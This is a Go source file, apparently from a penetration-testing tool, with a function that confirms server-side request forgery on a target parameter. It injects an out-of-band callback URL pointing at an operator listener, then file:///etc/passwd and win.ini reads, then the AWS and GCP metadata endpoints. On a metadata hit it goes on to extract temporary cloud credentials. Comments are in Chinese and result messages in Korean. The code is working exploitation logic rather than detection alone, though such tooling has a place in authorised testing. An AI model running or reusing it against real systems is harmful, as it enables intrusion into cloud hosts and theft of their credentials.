package validators

import (
	"context"
	"fmt"
	"net/http"
	"strings"
	"time"
)

// SSRFOOB 是外带回连的接入面：工具层用 listener.Manager 实现它（起临时监听、
// 按超时查会话 Preview 是否含 token），validators 包保持纯函数。
type SSRFOOB struct {
	// Base 是回连 URL 前缀（不含 token），形如 http://<LHOST>:<LPORT>。
	// 空 = 无法外带（未配置出口解析/监听不可用），OOB 探针跳过。
	Base string
	// Note 是外带通道不可用时的说明（透传进结果 Note）。
	Note string
	// Wait 是 OOB 等待时长（<=0 用默认 8s）。
	Wait time.Duration
	// WaitOOB 阻塞等待回连命中：返回 true 表示有连接携带 token。工具层查
	// listener 会话 Preview 实现。
	WaitOOB func(token string, timeout time.Duration) bool
}

// RunSSRF 验证 SSRF 类，三组探针：
//  1. OOB 型——参数注入回连 URL（http://cb/<token>），目标侧发起请求即命中
//     （最可靠的执行级证据）；依赖外带通道可用。
//  2. 文件读取响应型——file:///etc/passwd 等探针，断言响应含强特征；有响应
//     回读即强信号。
//  3. 云元数据型——169.254.169.254 等探针，断言响应含 ami-/instance-id 特征。
//
// verdict：OOB 命中 → pass；响应强特征命中 → pass（note 注明类型）；
// 全未命中 → fail（不代表无 SSRF，只代表本组探针没打出来）。
func RunSSRF(ctx context.Context, client *http.Client, targetURL, param, token string, oob SSRFOOB) *Result {
	var probes []ProbeResult

	// 1) OOB 回连（最优先；命中即结束）
	if oob.Base != "" && oob.WaitOOB != nil {
		oobURL := oob.Base + "/" + token
		for _, u := range probeURLs(targetURL, param, []string{oobURL}) {
			_, _, _, _ = probeGet(ctx, client, u) // 触发注入（响应内容无所谓）
		}
		wait := oob.Wait
		if wait <= 0 {
			wait = 8 * time.Second
		}
		hit := oob.WaitOOB(token, wait)
		probes = append(probes, ProbeResult{
			Name: "oob_callback", Injected: oobURL, Hit: hit,
			Detail: verdictText(hit,
				"대상 측이 콜백 주소로 요청을 시작함(OOB 세션이 프로브 token을 캡처함) — SSRF 실행 수준 증거",
				fmt.Sprintf("%s 내에 콜백 연결이 감지되지 않음", wait.Truncate(time.Millisecond)),
			),
		})
		if hit {
			return joinProbes("ssrf", token, probes, "OOB 적중: 대역 외 실행급 증거.")
		}
	}

	// 2) 文件读取响应型（SSRF-with-response 最常见形态）
	type respProbe struct {
		name    string
		value   string
		signals []string
	}
	fileProbes := []respProbe{
		{"file_passwd", "file:///etc/passwd", []string{"root:x:0:0", "root:x:0"}},
		{"file_win", "file:///c:/windows/win.ini", []string{"[fonts]", "[extensions]"}},
	}
	for _, fp := range fileProbes {
		for _, u := range probeURLs(targetURL, param, []string{fp.value}) {
			body, _, _, err := probeGet(ctx, client, u)
			hit := err == nil && containsAny(body, fp.signals)
			probes = append(probes, ProbeResult{
				Name: fp.name, Injected: fp.value, Hit: hit,
				Detail: verdictText(hit,
					"응답에 읽기 내용 강한 특징 포함("+firstHit(body, fp.signals)+"）—SSRF 파일 읽기 확인",
					"응답에 파일 내용 특징이 없음",
				),
			})
			if hit {
				return joinProbes("ssrf", token, probes, "응답 회수형 적중: 대상이 내부/로컬 리소스 내용을 응답에 담아 반환했습니다.")
			}
		}
	}

	// 3) 云元数据型
	metaProbes := []respProbe{
		{"meta_aws", "http://169.254.169.254/latest/meta-data/", []string{"ami-", "instance-id", "iam/security-credentials"}},
		{"meta_gcp", "http://metadata.google.internal/computeMetadata/v1/", []string{"computeMetadata", "instance"}},
	}
	var creds []CloudCredentials
	for _, mp := range metaProbes {
		for _, u := range probeURLs(targetURL, param, []string{mp.value}) {
			body, _, _, err := probeGet(ctx, client, u)
			hit := err == nil && containsAny(body, mp.signals)
			probes = append(probes, ProbeResult{
				Name: mp.name, Injected: mp.value, Hit: hit,
				Detail: verdictText(hit,
					"응답에 클라우드 메타데이터 특성 포함 — SSRF가 클라우드 메타데이터 서비스에 도달",
					"응답 메타데이터 특징 없음",
				),
			})
			if hit {
				// 云元数据凭据深取（v0.4.93 能力域 #11）：提取临时凭据作为强证据。
				creds = ProbeCloudMeta(ctx, client, mp.value, mapName(mp.name))
				if len(creds) > 0 {
					r := joinProbes("ssrf", token, probes, "클라우드 메타데이터가 적중되었고 자격 증명이 추출되었습니다(credentials 필드 참조).")
					r.Credentials = creds
					return r
				}
				return joinProbes("ssrf", token, probes, "클라우드 메타데이터 적중: 클라우드 자격 증명 유출 경로로 영향 평가(자격 증명 심층 획득 실패, 전체 SSRF 페이로드 수동 실행 가능).")
			}
		}
	}
	note := ""
	if oob.Note != "" {
		note = oob.Note
	}
	return joinProbes("ssrf", token, probes, note)
}

// mapName 把探针名映射到云厂商（凭据深取入口用）。
func mapName(probeName string) string {
	if strings.HasPrefix(probeName, "meta_gcp") {
		return "gcp"
	}
	return "aws"
}

// containsAny 判断响应是否含任一强特征。
func containsAny(body string, signals []string) bool {
	for _, s := range signals {
		if s != "" && stringsContains(body, s) {
			return true
		}
	}
	return false
}

// firstHit 返回首个命中的特征串（给结论文案用）。
func firstHit(body string, signals []string) string {
	for _, s := range signals {
		if s != "" && stringsContains(body, s) {
			return s
		}
	}
	return ""
}
